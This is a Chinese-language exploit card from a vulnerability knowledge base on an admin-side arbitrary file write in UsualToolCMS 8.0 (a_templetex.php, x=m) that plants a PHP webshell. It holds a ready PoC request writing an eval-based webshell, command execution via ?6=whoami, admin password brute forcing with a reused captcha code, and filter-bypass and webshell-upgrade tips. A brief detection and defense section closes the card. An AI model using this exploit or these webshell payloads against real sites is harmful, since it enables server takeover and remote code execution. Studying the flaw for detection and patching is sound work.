---
id: web-generic-file-upload-usualtool-templetex-file-put-contents
title: UsualToolCMS 8.0 后台 a_templetex.php?x=m 参数直入 file_put_contents：filename/dir/content 可控写 PHP WebShell
type: scenario
domain: web
path: web/generic/file-upload
technique: usualtool-templetex-file-put-contents-webshell
tags:
- php
- usualtoolcms
- cms
- arbitrary-file-write
- file-put-contents
- webshell
- backend
cve: []
severity: high
confidence: medium
affected_versions: usualtoolCMS 8.0 Release
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:08:13+08:00'
  notes: '已对照原文与截图核对：img32 后台登录 uuser=admin&upass=$123$&ucode=2421；img33 Burp Intruder 口令表；img34 a_templetex.php x=m 分支 filename/dir/content 直入 file_put_contents；img35 POST filename=123.php&content=<?php eval($_REQUEST[6]);?>；img36 /123.php 报 Notice: Undefined offset: 6 in C:\phpStudy\WWW\UsualToolCMS\123.php，证明落盘执行。卡内已如实注明源码截图含 .cms 后缀处理与实测 123.php 的版本差异。affected_versions 按原文 8.0 Release 设置。判重：与 LMXCMS 模板编辑、ZBZCMS 文件编辑、HadSky 等产品/端点不同，dedup 全 related/new，dup-scan 无本卡 pair。未复现。'
url: /docs/web/generic/file-upload/web-generic-file-upload-usualtool-templetex-file-put-contents/
draft: false
kb_aliases:
- UsualToolCMS 任意文件写入
- a_templetex.php file_put_contents
- UsualToolCMS getshell
- 模板文件写入
- 后台写马
---

## 一句话结论

UsualToolCMS 8.0 Release 后台的 `a_templetex.php` 在 `x=m` 分支把 POST 的 `filename`、`dir`、`content` 等参数直接用于 `file_put_contents()`，只做了 `str_replace('..','')` 级处理；登录后台后提交 `filename=123.php&content=<?php eval($_REQUEST[6]);?>`，即可在站点目录写出 PHP 文件并访问执行，形成后台任意文件写入 → WebShell。

## 原理

- **危险函数与分支**：`a_templetex.php` 中 `if($x=="m")` 分支：
  - `$files = explode(".", str_replace("..","", $_POST["filename"])); $filename = $files[0];`
  - `$dir = str_replace("..","", $_POST["dir"]);`
  - `$content = UsualToolCMS::sqlcheckx($_POST["content"]);`
  - `$filenames = "../".$dir."/".$filename;`（原文截图包含后续路径拼接/后缀处理），随后 `file_put_contents($filenames, $contents);`。
- **为什么可控**：`filename`、`dir`、`content` 全部来自 POST；`str_replace('..','')` 只阻断最简单的跨目录，无法阻止在可控目录内写入任意文件名与任意内容，且 `content` 的 `sqlcheckx` 只做 SQL 字符过滤，不影响 PHP 代码。
- **为什么能执行**：写入路径落在站点 Web 目录下（原文最终为站点根的 `123.php`），PHP 文件被请求时由 Web 服务器正常解析，`<?php eval($_REQUEST[6]);?>` 直接执行任意代码。
- **后台入口**：该文件属于后台模板/文件管理功能，需先取得后台会话；原文同时提到登录验证码可绕过（用固定 `ucode` 在 Burp Intruder 中尝试账号口令），但未展开具体绕过原理，复现时应优先确认目标版本的验证码逻辑。
- **版本相关**：原文源码片段中路径拼接可能额外附带固定后缀（截图含后缀处理），而实测文件为 `123.php`；不同版本/补丁的实现细节可能不同，复现前应以目标实际源码确认最终落盘路径。

## 触发条件

- 目标为 usualtoolCMS 8.0 Release（原文标注）。
- 已取得后台管理员会话（或结合验证码绕过/弱口令）。
- `a_templetex.php` 可访问，`x=m` 分支未被禁用，站点目录对 Web 进程可写。
- 目标 PHP 版本可解析写入的文件内容。

## 利用步骤

1. 登录后台（原文演示验证码可绕过，Burp Intruder 尝试后台口令）。
2. 抓取/构造 `POST /cmsadmin/a_templetex.php?x=m` 请求。
3. 提交 body：`filename=123.php&content=<?php eval($_REQUEST[6]);?>`（可加 `dir`/`id`/`tp` 等参数按实现调整）。
4. `file_put_contents` 把内容写入站点目录（原文为 `UsualToolCMS/123.php`）。
5. 访问 `http://target/123.php?6=whoami`，页面返回命令结果（原文首次访问因未带参数出现 `Undefined offset: 6` 的 Notice，证明文件已落盘并执行）。
6. 用管理工具连接或继续写入更完整的内存马/大马。

## PoC

```http
POST /cmsadmin/a_templetex.php?x=m HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin-session>

filename=123.php&content=<?php eval($_REQUEST[6]);?>
```

访问验证：`GET /123.php?6=whoami`。

## 变体与关联

- 同类"后台参数直入 file_put_contents"的 CMS 文件管理/模板编辑入口很多（库内已有 icpas、LMXCMS 等文件写入卡）。
- 若内容过滤拦截 `<?php`，可尝试短标签 `<?=`、大小写变体、Base64 解码器或图片马配合解析漏洞。
- 后台验证码绕过/弱口令是前置条件，库内可搭配通用登录爆破与验证码复用卡。

## 检测与防御

- 检测：后台 `a_templetex.php` 请求中 `content` 含 PHP 标签、`filename` 以 `.php` 结尾；站点目录新增来源不明的 PHP 文件；访问新 PHP 文件时携带 `?6=`/`?cmd=` 等参数。
- 防御：后台文件写入仅允许白名单目录与扩展名，内容做 PHP 标签过滤；移除或限制模板编辑功能；后台登录加验证码一次性校验与强口令；站点目录按需只读、禁止 Web 进程写入可解析目录；WAF 拦截 `file_put_contents` 参数特征。
